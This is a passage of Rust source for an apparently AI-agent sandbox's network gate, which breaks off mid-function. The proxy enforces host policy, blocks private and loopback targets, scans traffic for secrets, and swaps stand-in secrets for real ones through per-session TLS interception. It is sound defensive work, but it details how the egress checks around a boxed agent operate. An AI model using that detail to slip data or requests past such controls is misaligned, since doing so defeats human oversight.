//! The network gate: an HTTP proxy on a Unix socket.
//!
//! CONNECT and plain HTTP are decided by host name (or address/CIDR) using the
//! policy. Before anything is resolved or sent, hostnames/URLs, headers, the
//! initial CONNECT bytes and request bodies are scanned for canary tokens
//! and real secret patterns. The proxy resolves names itself and refuses
//! loopback / private / link-local targets unless an exact literal allow entry
//! names them (local tests only), so a hostname cannot rebind or SSRF into
//! host services.
//!
//! For hosts listed in `[secrets.<name>] for = [...]`, the proxy opens TLS with
//! a certificate from its own per-session CA (trusted only inside the box) and
//! swaps the secret's stand-in for the real value in the request. All other
//! HTTPS traffic stays an opaque, address-checked tunnel.

use crate::approval::{Answer, ApprovalService, Question};
use crate::policy::{Decision, Policy, Verdict, normalize_host};
use crate::secret_scan::{Finding, Scanner};
use crate::secrets::{SecretSet, StandinBlock};
use crate::taint::TaintState;
use rcgen::{
    BasicConstraints, CertificateParams, DistinguishedName, DnType, ExtendedKeyUsagePurpose, IsCa,
    Issuer, KeyPair, KeyUsagePurpose, SanType, date_time_ymd,
};
use rustls::pki_types::{CertificateDer, PrivateKeyDer, PrivatePkcs8KeyDer, ServerName};
use rustls::{
    ClientConfig, ClientConnection, RootCertStore, ServerConfig, ServerConnection, StreamOwned,
};
use sha2::{Digest, Sha256};
use std::fs;
use std::io::{self, Read, Write};
use std::net::{IpAddr, SocketAddr, TcpStream, ToSocketAddrs};
use std::os::unix::net::{UnixListener, UnixStream};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::thread::JoinHandle;
use std::time::Duration;

const MAX_BODY: usize = 16 * 1024 * 1024;

/// Extra proxy configuration. The default has no secrets (pure CONNECT/HTTP
/// gate); `extra_roots_der` is for deterministic local TLS tests.
#[derive(Clone, Default)]
pub struct ProxyConfig {
    pub secrets: SecretSet,
    pub extra_roots_der: Vec<Vec<u8>>,
    pub approvals: Option<Arc<ApprovalService>>,
    /// Additional hosts whose responses do not taint the session (the
    /// configured model server of `guard agent`).
    pub trusted_hosts: Vec<String>,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct DecisionEvent {
    pub host: String,
    pub verdict: Verdict,
    pub rule: String,
}

pub struct ProxyHandle {
    pub path: PathBuf,
    pub ca_pem: String,
    pub ca_der: Vec<u8>,
    stop: Arc<AtomicBool>,
    accept: Option<JoinHandle<()>>,
}

impl ProxyHandle {
    pub fn stop(&mut self) {
        self.stop.store(true, Ordering::SeqCst);
        if let Some(t) = self.accept.take() {
            let _ = t.join();
        }
        let _ = std::fs::remove_file(&self.path);
    }
}

impl Drop for ProxyHandle {
    fn drop(&mut self) {
        self.stop();
    }
}

/// A host-side loopback TCP listener that forwards to the proxy Unix socket.
/// macOS cannot bind-mount the socket into the box, so the boxed command
/// reaches the proxy over 127.0.0.1:<port> and the sandbox allows only that
/// port; Linux uses the in-box relay instead.
pub struct TcpForward {
    pub port: u16,
    stop: Arc<AtomicBool>,
    accept: Option<JoinHandle<()>>,
}

impl TcpForward {
    pub fn stop(&mut self) {
        self.stop.store(true, Ordering::SeqCst);
        if let Some(t) = self.accept.take() {
            let _ = t.join();
        }
    }
}

impl Drop for TcpForward {
    fn drop(&mut self) {
        self.stop();
    }
}

pub fn forward_tcp(socket_path: &Path) -> io::Result<TcpForward> {
    let listener = std::net::TcpListener::bind(("127.0.0.1", 0))?;
    listener.set_nonblocking(true)?;
    let port = listener.local_addr()?.port();
    let path = socket_path.to_path_buf();
    let stop = Arc::new(AtomicBool::new(false));
    let stop_thread = stop.clone();
    let accept = std::thread::spawn(move || {
        while !stop_thread.load(Ordering::SeqCst) {
            match listener.accept() {
                Ok((stream, _)) => {
                    let _ = stream.set_nonblocking(false);
                    let path = path.clone();
                    std::thread::spawn(move || {
                        let _ = forward_to_unix(stream, &path);
                    });
                }
                Err(e) if e.kind() == io::ErrorKind::WouldBlock => {
                    std::thread::sleep(Duration::from_millis(5));
                }
                Err(_) => std::thread::sleep(Duration::from_millis(10)),
            }
        }
    });
    Ok(TcpForward {
        port,
        stop,
        accept: Some(accept),
    })
}

fn forward_to_unix(mut tcp: TcpStream, socket: &Path) -> io::Result<()> {
    let mut unix = match UnixStream::connect(socket) {
        Ok(u) => u,
        Err(_) => {
            let _ = tcp.write_all(
                b"HTTP/1.1 502 Bad Gateway\r\nContent-Length: 27\r\nConnection: close\r\n\r\nproxy socket unreachable\n",
            );
            return Ok(());
        }
    };
    let _ = tcp.set_nodelay(true);
    let mut tcp2 = tcp.try_clone()?;
    let mut unix2 = unix.try_clone()?;
    let t = std::thread::spawn(move || {
        let _ = io::copy(&mut tcp2, &mut unix2);
        let _ = unix2.shutdown(std::net::Shutdown::Write);
    });
    let _ = io::copy(&mut unix, &mut tcp);
    let _ = tcp.shutdown(std::net::Shutdown::Write);
    let _ = t.join();
    Ok(())
}

struct Ca {
    issuer: Mutex<Issuer<'static, KeyPair>>,
    pem: String,
    der: Vec<u8>,
}

impl Ca {
    fn new() -> io::Result<Self> {
        let mut params = CertificateParams::new(Vec::<String>::new()).map_err(io_invalid)?;
        params.is_ca = IsCa::Ca(BasicConstraints::Unconstrained);
        let mut dn = DistinguishedName::new();
        dn.push(DnType::OrganizationName, "guard");
        dn.push(DnType::CommonName, "guard local proxy CA");
        params.distinguished_name = dn;
        params.key_usages.push(KeyUsagePurpose::KeyCertSign);
        params.key_usages.push(KeyUsagePurpose::CrlSign);
        params.key_usages.push(KeyUsagePurpose::DigitalSignature);
        params.not_before = date_time_ymd(2020, 1, 1);
        params.not_after = date_time_ymd(2099, 1, 1);
        let key = KeyPair::generate().map_err(io_invalid)?;
        let cert = params.self_signed(&key).map_err(io_invalid)?;
        let pem = cert.pem();
        let der = cert.der().to_vec();
        let issuer = Issuer::new(params, key);
        Ok(Self {
            issuer: Mutex::new(issuer),
            pem,
            der,
        })
    }

    fn leaf(
        &self,
        host: &str,
    ) -> io::Result<(Vec<CertificateDer<'static>>, PrivateKeyDer<'static>)> {
        let mut params = CertificateParams::default();
        let mut dn = DistinguishedName::new();
        dn.push(DnType::CommonName, host.to_string());
        params.distinguished_name = dn;
        let san = match host.parse::<IpAddr>() {
            Ok(ip) => SanType::IpAddress(ip),
            Err(_) => SanType::DnsName(
                host.to_string()
                    .try_into()
                    .map_err(|_| io::Error::new(io::ErrorKind::InvalidInput, "bad host name"))?,
            ),
        };
        params.subject_alt_names = vec![san];
        params
            .extended_key_usages
            .push(ExtendedKeyUsagePurpose::ServerAuth);
        params.key_usages.push(KeyUsagePurpose::DigitalSignature);
        params.not_before = date_time_ymd(2020, 1, 1);
        params.not_after = date_time_ymd(2099, 1, 1);
        let key = KeyPair::generate().map_err(io_invalid)?;
        let issuer = self
            .issuer
            .lock()
            .map_err(|_| io::Error::other("CA lock poisoned"))?;
        let cert = params.signed_by(&key, &issuer).map_err(io_invalid)?;
        let cert_der = cert.der().clone();
        let key_der = PrivateKeyDer::Pkcs8(PrivatePkcs8KeyDer::from(key.serialize_der()));
        Ok((vec![cert_der], key_der))
    }
}

fn io_invalid<E: std::fmt::Display>(e: E) -> io::Error {
    io::Error::new(io::ErrorKind::InvalidData, e.to_string())
}

struct TlsState {
    ca: Ca,
    upstream: Arc<ClientConfig>,
    secrets: SecretSet,
    approvals: Option<Arc<ApprovalService>>,
    taint: TaintState,
}

fn build_upstream(extra_roots_der: &[Vec<u8>]) -> io::Result<Arc<ClientConfig>> {
    let mut roots = RootCertStore::empty();
    roots.extend(webpki_roots::TLS_SERVER_ROOTS.iter().cloned());
    for der in extra_roots_der {
        roots
            .add(CertificateDer::from(der.clone()))
            .map_err(io_invalid)?;
    }
    let mut cfg = ClientConfig::builder()
        .with_root_certificates(roots)
        .with_no_client_auth();
    cfg.alpn_protocols = vec![b"http/1.1".to_vec()];
    Ok(Arc::new(cfg))
}

fn write_ca_bundle(socket_path: &Path, ca_pem: &str) -> io::Result<PathBuf> {
    let parent = socket_path
        .parent()
        .ok_or_else(|| io::Error::new(io::ErrorKind::InvalidInput, "socket path has no folder"))?;
    let bundle_path = parent.join("ca.pem");
    let mut bundle = String::new();
    for p in [
        "/etc/ssl/certs/ca-certificates.crt",
        "/etc/pki/tls/certs/ca-bundle.crt",
        "/etc/ssl/cert.pem",
    ] {
        if let Ok(s) = fs::read_to_string(p)
            && !s.trim().is_empty()
        {
            bundle.push_str(&s);
            if !bundle.ends_with('\n') {
                bundle.push('\n');
            }
            break;
        }
    }
    bundle.push_str(ca_pem);
    if !bundle.ends_with('\n') {
        bundle.push('\n');
    }
    fs::write(&bundle_path, bundle)?;
    use std::os::unix::fs::PermissionsExt;
    let _ = fs::set_permissions(&bundle_path, fs::Permissions::from_mode(0o644));
    Ok(bundle_path)
}

pub fn start(
    socket_path: &Path,
    policy: Policy,
    scanner: Scanner,
    events: Arc<Mutex<Vec<DecisionEvent>>>,
    config: ProxyConfig,
) -> io::Result<ProxyHandle> {
    let _ = std::fs::remove_file(socket_path);
    if let Some(parent) = socket_path.parent() {
        std::fs::create_dir_all(parent)?;
    }
    let ca = Ca::new()?;
    let ca_pem = ca.pem.clone();
    let ca_der = ca.der.clone();
    write_ca_bundle(socket_path, &ca_pem)?;
    let upstream = build_upstream(&config.extra_roots_der)?;
    let tls = Arc::new(TlsState {
        ca,
        upstream,
        secrets: config.secrets,
        approvals: config.approvals,
        taint: TaintState::with_trusted(config.trusted_hosts),
    });
    let listener = UnixListener::bind(socket_path)?;
    listener.set_nonblocking(true)?;
    use std::os::unix::fs::PermissionsExt;
    let _ = std::fs::set_permissions(socket_path, std::fs::Permissions::from_mode(0o600));
    let stop = Arc::new(AtomicBool::new(false));
    let stop_thread = stop.clone();
    let path = socket_path.to_path_buf();
    let accept = std::thread::spawn(move || {
        while !stop_thread.load(Ordering::SeqCst) {
            match listener.accept() {
                Ok((stream, _)) => {
                    let _ = stream.set_nonblocking(false);
                    let policy = policy.clone();
                    let scanner = scanner.clone();
                    let events = events.clone();
                    let tls = tls.clone();
                    std::thread::spawn(move || {
                        if let Err(e) = handle_client(stream, &policy, &scanner, &events, &tls)
                            && std::env::var_os("GUARD_DEBUG").is_some()
                        {
                            eprintln!("guard proxy: {e}");
                        }
                    });
                }
                Err(e) if e.kind() == io::ErrorKind::WouldBlock => {
                    std::thread::sleep(Duration::from_millis(10));
                }
                Err(_) => std::thread::sleep(Duration::from_millis(20)),
            }
        }
    });
    Ok(ProxyHandle {
        path,
        ca_pem,
        ca_der,
        stop,
        accept: Some(accept),
    })
}

fn handle_client(
    mut client: UnixStream,
    policy: &Policy,
    scanner: &Scanner,
    events: &Arc<Mutex<Vec<DecisionEvent>>>,
    tls: &TlsState,
) -> io::Result<()> {
    client.set_read_timeout(Some(Duration::from_secs(60)))?;
    client.set_write_timeout(Some(Duration::from_secs(60)))?;
    let (head, rest) = read_headers(&mut client)?;
    let mut lines = head.split("\r\n");
    let Some(first) = lines.next() else {
        return write_response(&mut client, 400, "Bad Request", "empty request\n");
    };
    let mut parts = first.split_whitespace();
    let (Some(method), Some(target), Some(_version)) = (parts.next(), parts.next(), parts.next())
    else {
        return write_response(&mut client, 400, "Bad Request", "bad request line\n");
    };
    if method.eq_ignore_ascii_case("CONNECT") {
        return handle_connect(client, target, &head, &rest, policy, scanner, events, tls);
    }
    handle_http(
        client, method, target, &head, &rest, policy, scanner, events, tls,
    )
}

fn reject_secret<W: Write>(
    client: &mut W,
    events: &Arc<Mutex<Vec<DecisionEvent>>>,
    host_log: &str,
    finding: &Finding,
) -> io::Result<()> {
    let rule = finding.rule();
    record(events, host_log.to_string(), Verdict::Block, rule.clone());
    write_response(
        client,
        403,
        "Forbidden",
        &format!("blocked by guard: outgoing secret ({rule})\n"),
    )
}

#[allow(clippy::too_many_arguments)]
fn handle_connect(
    mut client: UnixStream,
    target: &str,
    head: &str,
    rest: &[u8],
    policy: &Policy,
    scanner: &Scanner,
    events: &Arc<Mutex<Vec<DecisionEvent>>>,
    tls: &TlsState,
) -> io::Result<()> {
    let (host_raw, port) = match split_authority(target, 443) {
        Ok(v) => v,
        Err(e) => {
            record(
                events,
                "<invalid>".into(),
                Verdict::Block,
                "invalid-host".into(),
            );
            return write_response(&mut client, 400, "Bad Request", &format!("bad host: {e}\n"));
        }
    };
    let host_secret = scanner.scan_text(&host_raw);
    if let Some(f) = host_secret
        .clone()
        .or_else(|| scanner.scan_text(head))
        .or_else(|| scanner.scan_bytes(rest))
    {
        let log_host = if host_secret.is_some() {
            "<redacted>".to_string()
        } else {
            normalize_host(&host_raw).unwrap_or_else(|_| "<invalid>".into())
        };
        return reject_secret(&mut client, events, &log_host, &f);
    }
    let host = match normalize_host(&host_raw) {
        Ok(h) => h,
        Err(_) => {
            record(
                events,
                "<invalid>".into(),
                Verdict::Block,
                "invalid-host".into(),
            );
            return write_response(&mut client, 400, "Bad Request", "bad host\n");
        }
    };
    let dec = policy.decide_network(&host);
    if dec.verdict == Verdict::Block {
        record(events, host.clone(), dec.verdict, dec.rule.clone());
        return write_response(
            &mut client,
            403,
            "Forbidden",
            &format!("blocked by guard: {host} ({})\n", dec.rule),
        );
    }
    let (addrs, addr_ask) = match checked_addrs(&host, port, policy) {
        Ok(a) => a,
        Err(e) => {
            record(events, host.clone(), Verdict::Block, e.rule.clone());
            return write_response(
                &mut client,
                403,
                "Forbidden",
                &format!("blocked by guard: {host} ({})\n", e.rule),
            );
        }
    };
    let dec = match addr_ask {
        Some(a) if dec.verdict == Verdict::Allow => a,
        _ => dec,
    };
    let dec = match network_allowed(dec, tls, &host, port, "CONNECT", "", 0) {
        Ok(d) => d,
        Err((verdict, rule, msg)) => {
            record(events, host.clone(), verdict, rule);
            return write_response(&mut client, 403, "Forbidden", &msg);
        }
    };
    if tls.secrets.covers_host(&host) {
        return handle_connect_mitm(
            client,
            &host,
            port,
            &addrs,
            dec.rule.clone(),
            rest,
            scanner,
            events,
            tls,
        );
    }
    let upstream = match connect_any(&addrs) {
        Ok(s) => s,
        Err(e) => {
            record(events, host.clone(), Verdict::Allow, dec.rule.clone());
            return write_response(
                &mut client,
                502,
                "Bad Gateway",
                &format!("upstream {host}:{port}: {e}\n"),
            );
        }
    };
    record(events, host.clone(), Verdict::Allow, dec.rule.clone());
    client.write_all(b"HTTP/1.1 200 Connection Established\r\n\r\n")?;
    if !rest.is_empty() {
        let mut up = upstream.try_clone()?;
        up.write_all(rest)?;
    }
    tunnel(client, upstream, &host, &tls.taint, events)
}

/// Terminate client TLS with guard's per-session CA, inspect/rewrite one HTTP
/// request (stand-in -> real secret for allowed hosts only), then re-seal it to
/// the upstream server with normal certificate verification.
#[allow(clippy::too_many_arguments)]
fn handle_connect_mitm(
    mut client: UnixStream,
    host: &str,
    port: u16,
    addrs: &[SocketAddr],
    allow_rule: String,
    rest: &[u8],
    scanner: &Scanner,
    events: &Arc<Mutex<Vec<DecisionEvent>>>,
    tls: &TlsState,
) -> io::Result<()> {
    let (certs, key) = tls.ca.leaf(host)?;
    let mut server_cfg = ServerConfig::builder()
        .with_no_client_auth()
        .with_single_cert(certs, key)
        .map_err(io_invalid)?;
    server_cfg.alpn_protocols = vec![b"http/1.1".to_vec()];
    let server_cfg = Arc::new(server_cfg);
    let upstream_tcp = match connect_any(addrs) {
        Ok(s) => s,
        Err(e) => {
            record(events, host.to_string(), Verdict::Allow, allow_rule);
            return write_response(
                &mut client,
                502,
                "Bad Gateway",
                &format!("upstream {host}:{port}: {e}\n"),
            );
        }
    };
    client.write_all(b"HTTP/1.1 200 Connection Established\r\n\r\n")?;
    client.flush()?;
    let server_conn =
        ServerConnection::new(server_cfg).map_err(|e| io::Error::other(e.to_string()))?;
    let sock = PrefixedStream::new(client, rest.to_vec());
    let mut down = StreamOwned::new(server_conn, sock);
    let (head, early) = read_headers(&mut down)?;
    let mut lines = head.split("\r\n");
    let Some(first) = lines.next() else {
        return write_response(&mut down, 400, "Bad Request", "empty request\n");
    };
    let mut parts = first.split_whitespace();
    let (Some(method), Some(target), Some(_version)) = (parts.next(), parts.next(), parts.next())
    else {
        return write_response(&mut down, 400, "Bad Request", "bad request line\n");
    };
    if method.eq_ignore_ascii_case("CONNECT") {
        return write_response(&mut down, 400, "Bad Request", "bad inner method\n");
    }
    if let Some(f) = scanner
        .scan_text(target)
        .or_else(|| scanner.scan_text(&head))
        .or_else(|| scanner.scan_bytes(&early))
    {
        return reject_secret(&mut down, events, host, &f);
    }
    let header_lines: Vec<&str> = head
        .split("\r\n")
        .skip(1)
        .filter(|l| !l.is_empty())
        .collect();
    let mut content_length: Option<usize> = None;
    let mut chunked = false;
    let mut expect_continue = false;
    let mut had_content_length = false;
    for line in &header_lines {
        let Some((name, value)) = line.split_once(':') else {
            continue;
        };
        let lname = name.trim().to_ascii_lowercase();
        let value = value.trim();
        match lname.as_str() {
            "content-length" => {
                had_content_length = true;
                content_length = match value.parse::<usize>() {
                    Ok(n) => Some(n),
                    Err(_) => {
                        record(
                            events,
                            host.to_string(),
                            Verdict::Block,
                            "bad-content-length".into(),
                        );
                        return write_response(
                            &mut down,
                            400,
                            "Bad Request",
                            "bad content-length\n",
                        );
                    }
                };
            }
            "transfer-encoding" if value.to_ascii_lowercase().contains("chunked") => {
                chunked = true;
            }
            "expect" if value.to_ascii_lowercase().contains("100-continue") => {
                expect_continue = true;
            }
            _ => {}
        }
    }
    if expect_continue {
        down.write_all(b"HTTP/1.1 100 Continue\r\n\r\n")?;
        down.flush()?;
    }
    let body = match read_body(&mut down, &early, content_length, chunked) {
        Ok(b) => b,
        Err(BodyError::TooLarge) => {
            record(
                events,
                host.to_string(),
                Verdict::Block,
                "body-too-large".into(),
            );
            return write_response(
                &mut down,
                413,
                "Payload Too Large",
                "blocked by guard: request body too large to scan\n",
            );
        }
        Err(BodyError::Io) => {
            record(events, host.to_string(), Verdict::Block, "bad-body".into());
            return write_response(&mut down, 400, "Bad Request", "bad request body\n");
        }
    };
    if let Some(f) = scanner.scan_bytes(&body) {
        return reject_secret(&mut down, events, host, &f);
    }

    // Rewrite stand-ins. Real values exist only here in the proxy process.
    let mut swaps: Vec<String> = Vec::new();
    let target_rw = match tls.secrets.rewrite(host, target.as_bytes()) {
        Ok(r) => r,
        Err(block) => return reject_standin(&mut down, events, host, &block),
    };
    swaps.extend(target_rw.used);
    let mut rewritten_headers: Vec<Vec<u8>> = Vec::new();
    for line in &header_lines {
        if line_lower(line).starts_with("content-length:") {
            continue;
        }
        let rw = match tls.secrets.rewrite(host, line.as_bytes()) {
            Ok(r) => r,
            Err(block) => return reject_standin(&mut down, events, host, &block),
        };
        for u in rw.used {
            if !swaps.contains(&u) {
                swaps.push(u);
            }
        }
        rewritten_headers.push(rw.data);
    }
    let body_rw = match tls.secrets.rewrite(host, &body) {
        Ok(r) => r,
        Err(block) => return reject_standin(&mut down, events, host, &block),
    };
    for u in body_rw.used {
        if !swaps.contains(&u) {
            swaps.push(u);
        }
    }

    let mut out = Vec::new();
    out.extend_from_slice(method.as_bytes());
    out.push(b' ');
    out.extend_from_slice(&target_rw.data);
    out.extend_from_slice(b" HTTP/1.1\r\n");
    let mut saw_connection = false;
    for line in &rewritten_headers {
        let low = line_lower_bytes(line);
        if low.starts_with(b"proxy-connection:")
            || low.starts_with(b"proxy-authorization:")
            || low.starts_with(b"expect:")
            || low.starts_with(b"transfer-encoding:")
        {
            continue;
        }
        if low.starts_with(b"connection:") {
            saw_connection = true;
            out.extend_from_slice(b"Connection: close\r\n");
            continue;
        }
        out.extend_from_slice(line);
        out.extend_from_slice(b"\r\n");
    }
    if chunked || had_content_length || !body_rw.data.is_empty() {
        out.extend_from_slice(format!("Content-Length: {}\r\n", body_rw.data.len()).as_bytes());
    }
    if !saw_connection {
        out.extend_from_slice(b"Connection: close\r\n");
    }
    out.extend_from_slice(b"\r\n");
    out.extend_from_slice(&body_rw.data);

    let server_name = server_name_for(host)?;
    let client_conn = ClientConnection::new(tls.upstream.clone(), server_name)
        .map_err(|e| io::Error::other(e.to_string()))?;
    let mut up = StreamOwned::new(client_conn, upstream_tcp);
    record(events, host.to_string(), Verdict::Allow, allow_rule.clone());
    if let Err(e) = up.write_all(&out).and_then(|_| up.flush()) {
        let _ = write_response(
            &mut down,
            502,
            "Bad Gateway",
            &format!("upstream TLS {host}:{port}: {e}\n"),
        );
        return Ok(());
    }
    for name in swaps {
        record(
            events,
            host.to_string(),
            Verdict::Allow,
            format!("secret-swap:{name}"),
        );
    }
    let _ = forward_http_response(&mut up, &mut down, host, &tls.taint, events);
    down.conn.send_close_notify();
    let _ = down.flush();
    Ok(())
}

fn reject_standin<W: Write>(
    client: &mut W,
    events: &Arc<Mutex<Vec<DecisionEvent>>>,
    host: &str,
    block: &StandinBlock,
) -> io::Result<()> {
    let rule = format!("secret-standin:{}", block.name);
    record(events, host.to_string(), Verdict::Block, rule.clone());
    write_response(
        client,
        403,
        "Forbidden",
        &format!(
            "blocked by guard: secret placeholder for {} is not allowed for {}\n",
            block.name, host
        ),
    )
}

fn line_lower(line: &str) -> String {
    line.to_ascii_lowercase()
}

fn line_lower_bytes(line: &[u8]) -> Vec<u8> {
    line.iter().map(|b| b.to_ascii_lowercase()).collect()
}

fn server_name_for(host: &str) -> io::Result<ServerName<'static>> {
    if let Ok(ip) = host.parse::<IpAddr>() {
        return Ok(ServerName::IpAddress(ip.into()));
    }
    ServerName::try_from(host.to_string())
        .map_err(|_| io::Error::new(io::ErrorKind::InvalidInput, "bad upstream host name"))
}

struct PrefixedStream {
    inner: UnixStream,
    prefix: Vec<u8>,
    pos: usize,
}

impl PrefixedStream {
    fn new(inner: UnixStream, prefix: Vec<u8>) -> Self {
        Self {
            inner,
            prefix,
            pos: 0,
        }
    }
}

impl Read for PrefixedStream {
    fn read(&mut self, buf: &mut [u8]) -> io::Result<usize> {
        if self.pos < self.prefix.len() {
            let n = (self.prefix.len() - self.pos).min(buf.len());
            buf[..n].copy_from_slice(&self.prefix[self.pos..self.pos + n]);
            self.pos += n;
            return Ok(n);
        }
        self.inner.read(buf)
    }
}

impl Write for PrefixedStream {
    fn write(&mut self, buf: &[u8]) -> io::Result<usize> {
        self.inner.write(buf)
    }
    fn flush(&mut self) -> io::Result<()> {
        self.inner.flush()
    }
}

#[allow(clippy::too_many_arguments)]
fn handle_http(
    mut client: UnixStream,
    method: &str,
    target: &str,
    head: &str,
    rest: &[u8],
    policy: &Policy,
    scanner: &Scanner,
    events: &Arc<Mutex<Vec<DecisionEvent>>>,
    tls: &TlsState,
) -> io::Result<()> {
    // Plain HTTP: absolute-form URI.
    let Some(rest_target) = target
        .strip_prefix("http://")
        .or_else(|| target.strip_prefix("HTTP://"))
    else {
        return write_response(
            &mut client,
            400,
            "Bad Request",
            "guard proxy expects an http:// URL or CONNECT\n",
        );
    };
    let (authority, path) = match rest_target.find('/') {
        Some(i) => (&rest_target[..i], &rest_target[i..]),
        None => (rest_target, "/"),
    };
    let (host_raw, port) = match split_authority(authority, 80) {
        Ok(v) => v,
        Err(e) => {
            record(
                events,
                "<invalid>".into(),
                Verdict::Block,
                "invalid-host".into(),
            );
            return write_response(&mut client, 400, "Bad Request", &format!("bad host: {e}\n"));
        }
    };
    let host_secret = scanner.scan_text(&host_raw);
    if let Some(f) = host_secret
        .clone()
        .or_else(|| scanner.scan_text(head))
        .or_else(|| scanner.scan_bytes(rest))
    {
        let log_host = if host_secret.is_some() {
            "<redacted>".to_string()
        } else {
            normalize_host(&host_raw).unwrap_or_else(|_| "<invalid>".into())
        };
        return reject_secret(&mut client, events, &log_host, &f);
    }
    let host = match normalize_host(&host_raw) {
        Ok(h) => h,
        Err(_) => {
            record(
                events,
                "<invalid>".into(),
                Verdict::Block,
                "invalid-host".into(),
            );
            return write_response(&mut client, 400, "Bad Request", "bad host\n");
        }
    };
    let dec = policy.decide_network(&host);
    if dec.verdict == Verdict::Block {
        record(events, host.clone(), dec.verdict, dec.rule.clone());
        return write_response(
            &mut client,
            403,
            "Forbidden",
            &format!("blocked by guard: {host} ({})\n", dec.rule),
        );
    }

    let (addrs, addr_ask) = match checked_addrs(&host, port, policy) {
        Ok(a) => a,
        Err(e) => {
            record(events, host.clone(), Verdict::Block, e.rule.clone());
            return write_response(
                &mut client,
                403,
                "Forbidden",
                &format!("blocked by guard: {host} ({})\n", e.rule),
            );
        }
    };
    let dec = match addr_ask {
        Some(a) if dec.verdict == Verdict::Allow => a,
        _ => dec,
    };

    let mut content_length: Option<usize> = None;
    let mut chunked = false;
    let mut expect_continue = false;
    let header_lines: Vec<&str> = head
        .split("\r\n")
        .skip(1)
        .filter(|l| !l.is_empty())
        .collect();
    for line in &header_lines {
        let Some((name, value)) = line.split_once(':') else {
            continue;
        };
        let lname = name.trim().to_ascii_lowercase();
        let value = value.trim();
        match lname.as_str() {
            "content-length" => {
                content_length = match value.parse::<usize>() {
                    Ok(n) => Some(n),
                    Err(_) => {
                        record(
                            events,
                            host.clone(),
                            Verdict::Block,
                            "bad-content-length".into(),
                        );
                        return write_response(
                            &mut client,
                            400,
                            "Bad Request",
                            "bad content-length\n",
                        );
                    }
                };
            }
            "transfer-encoding" if value.to_ascii_lowercase().contains("chunked") => {
                chunked = true;
            }
            "expect" if value.to_ascii_lowercase().contains("100-continue") => {
                expect_continue = true;
            }
            _ => {}
        }
    }
    if expect_continue {
        client.write_all(b"HTTP/1.1 100 Continue\r\n\r\n")?;
    }
    let body = match read_body(&mut client, rest, content_length, chunked) {
        Ok(b) => b,
        Err(BodyError::TooLarge) => {
            record(
                events,
                host.clone(),
                Verdict::Block,
                "body-too-large".into(),
            );
            return write_response(
                &mut client,
                413,
                "Payload Too Large",
                "blocked by guard: request body too large to scan\n",
            );
        }
        Err(BodyError::Io) => {
            record(events, host.clone(), Verdict::Block, "bad-body".into());
            return write_response(&mut client, 400, "Bad Request", "bad request body\n");
        }
    };
    if let Some(f) = scanner.scan_bytes(&body) {
        return reject_secret(&mut client, events, &host, &f);
    }
    if let Some(name) = tls
        .secrets
        .find_standin(head.as_bytes())
        .or_else(|| tls.secrets.find_standin(rest))
        .or_else(|| tls.secrets.find_standin(&body))
    {
        let rule = format!("secret-standin:{name}");
        record(events, host.clone(), Verdict::Block, rule);
        return write_response(
            &mut client,
            403,
            "Forbidden",
            &format!("blocked by guard: secret placeholder for {name} must use HTTPS\n"),
        );
    }
    let dec = match network_allowed(dec, tls, &host, port, method, path, body.len()) {
        Ok(d) => d,
        Err((verdict, rule, msg)) => {
            record(events, host.clone(), verdict, rule);
            return write_response(&mut client, 403, "Forbidden", &msg);
        }
    };

    let mut upstream = match connect_any(&addrs) {
        Ok(s) => s,
        Err(e) => {
            record(events, host.clone(), Verdict::Allow, dec.rule.clone());
            return write_response(
                &mut client,
                502,
                "Bad Gateway",
                &format!("upstream {host}:{port}: {e}\n"),
            );
        }
    };
    record(events, host.clone(), Verdict::Allow, dec.rule.clone());
    let mut out = format!("{method} {path} HTTP/1.1\r\n");
    let mut saw_connection = false;
    for line in header_lines {
        let lower = line.to_ascii_lowercase();
        if lower.starts_with("proxy-connection:") || lower.starts_with("proxy-authorization:") {
            continue;
        }
        if lower.starts_with("connection:") {
            saw_connection = true;
            out.push_str("Connection: close\r\n");
            continue;
        }
        if lower.starts_with("expect:") {
            continue;
        }
        if chunked && lower.starts_with("transfer-encoding:") {
            continue;
        }
        out.push_str(line);
        out.push_str("\r\n");
    }
    if chunked {
        out.push_str(&format!("Content-Length: {}\r\n", body.len()));
    }
    if !saw_connection {
        out.push_str("Connection: close\r\n");
    }
    out.push_str("\r\n");
    upstream.write_all(out.as_bytes())?;
    if !body.is_empty() {
        upstream.write_all(&body)?;
    }
    let _ = forward_http_response(&mut upstream, &mut client, &host, &tls.taint, events);
    let _ = client.shutdown(std::net::Shutdown::Write);
    Ok(())
}

#[derive(Debug)]
enum BodyError {
    TooLarge,
    Io,
}

fn read_body<R: Read>(
    client: &mut R,
    rest: &[u8],
    content_length: Option<usize>,
    chunked: bool,
) -> Result<Vec<u8>, BodyError> {
    if chunked {
        let mut r = PrefixReader {
            client,
            prefix: rest.to_vec(),
            pos: 0,
        };
        return read_chunked(&mut r);
    }
    match content_length {
        Some(n) => {
            if n > MAX_BODY {
                return Err(BodyError::TooLarge);
            }
            let mut body = Vec::with_capacity(n.min(1024 * 1024));
            let take = rest.len().min(n);
            body.extend_from_slice(&rest[..take]);
            while body.len() < n {
                let want = (n - body.len()).min(64 * 1024);
                let start = body.len();
                body.resize(start + want, 0);
                client
                    .read_exact(&mut body[start..])
                    .map_err(|_| BodyError::Io)?;
            }
            Ok(body)
        }
        None => Ok(Vec::new()),
    }
}

struct PrefixReader<'a, R> {
    client: &'a mut R,
    prefix: Vec<u8>,
    pos: usize,
}

impl<R: Read> Read for PrefixReader<'_, R> {
    fn read(&mut self, buf: &mut [u8]) -> io::Result<usize> {
        if self.pos < self.prefix.len() {
            let n = (self.prefix.len() - self.pos).min(buf.len());
            buf[..n].copy_from_slice(&self.prefix[self.pos..self.pos + n]);
            self.pos += n;
            return Ok(n);
        }
        self.client.read(buf)
    }
}

fn read_crlf_line<R: Read>(r: &mut PrefixReader<'_, R>) -> Result<String, BodyError> {
    let mut line = Vec::new();
    loop {
        let mut b = [0u8; 1];
        let n = r.read(&mut b).map_err(|_| BodyError::Io)?;
        if n == 0 {
            return Err(BodyError::Io);
        }
        line.push(b[0]);
        if line.len() > 1024 {
            return Err(BodyError::TooLarge);
        }
        if line.ends_with(b"\r\n") {
            break;
        }
    }
    String::from_utf8(line[..line.len() - 2].to_vec()).map_err(|_| BodyError::Io)
}

fn read_chunked<R: Read>(r: &mut PrefixReader<'_, R>) -> Result<Vec<u8>, BodyError> {
    let mut body = Vec::new();
    loop {
        let line = read_crlf_line(r)?;
